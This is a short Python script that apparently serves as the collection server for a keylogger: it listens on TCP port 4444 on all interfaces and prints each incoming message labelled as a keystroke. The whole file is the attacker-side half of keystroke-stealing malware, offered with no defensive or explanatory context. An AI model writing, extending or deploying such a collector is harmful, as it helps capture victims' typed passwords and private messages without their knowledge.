import socket

HOST = '0.0.0.0'
PORT = 4444

with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
    s.bind((HOST, PORT))
    s.listen(5)
    print(f"[+] Server listening on port {PORT}...")

    while True:
        conn, addr = s.accept()
        with conn:
            print(f"[+] Connection from {addr}")
            data = conn.recv(1024)
            if data:
                print("Keystroke:", data.decode('utf-8'))
